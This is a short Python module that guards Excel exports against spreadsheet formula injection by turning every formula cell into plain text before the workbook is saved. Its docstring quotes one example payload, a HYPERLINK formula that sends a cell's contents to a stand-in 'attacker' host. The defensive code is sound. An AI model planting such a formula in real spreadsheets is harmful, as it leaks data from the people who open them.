"""Protection against spreadsheet formula injection (CWE-1236) in Excel exports.

openpyxl stores any string that starts with "=" as a live formula. Document names,
versions and owners are typed by users, so a name such as
``=HYPERLINK("http://attacker/?d="&B5, "Open")`` would become an active formula
when Team ERM or the PoRR Desk opens an export.

``neutralize_formulas`` is called on every workbook immediately before it is saved.
It converts every formula cell into a plain text cell: the text is shown exactly
as typed, but Excel never evaluates it. PoRR exports contain no intentional
formulas; if one is ever needed, add it after this call.
"""


def neutralize_formulas(workbook):
    """Store every formula cell in ``workbook`` as plain text. Returns the count changed."""
    changed = 0
    for worksheet in workbook.worksheets:
        for row in worksheet.iter_rows():
            for cell in row:
                if cell.data_type == "f":
                    cell.data_type = "s"
                    changed += 1
    return changed
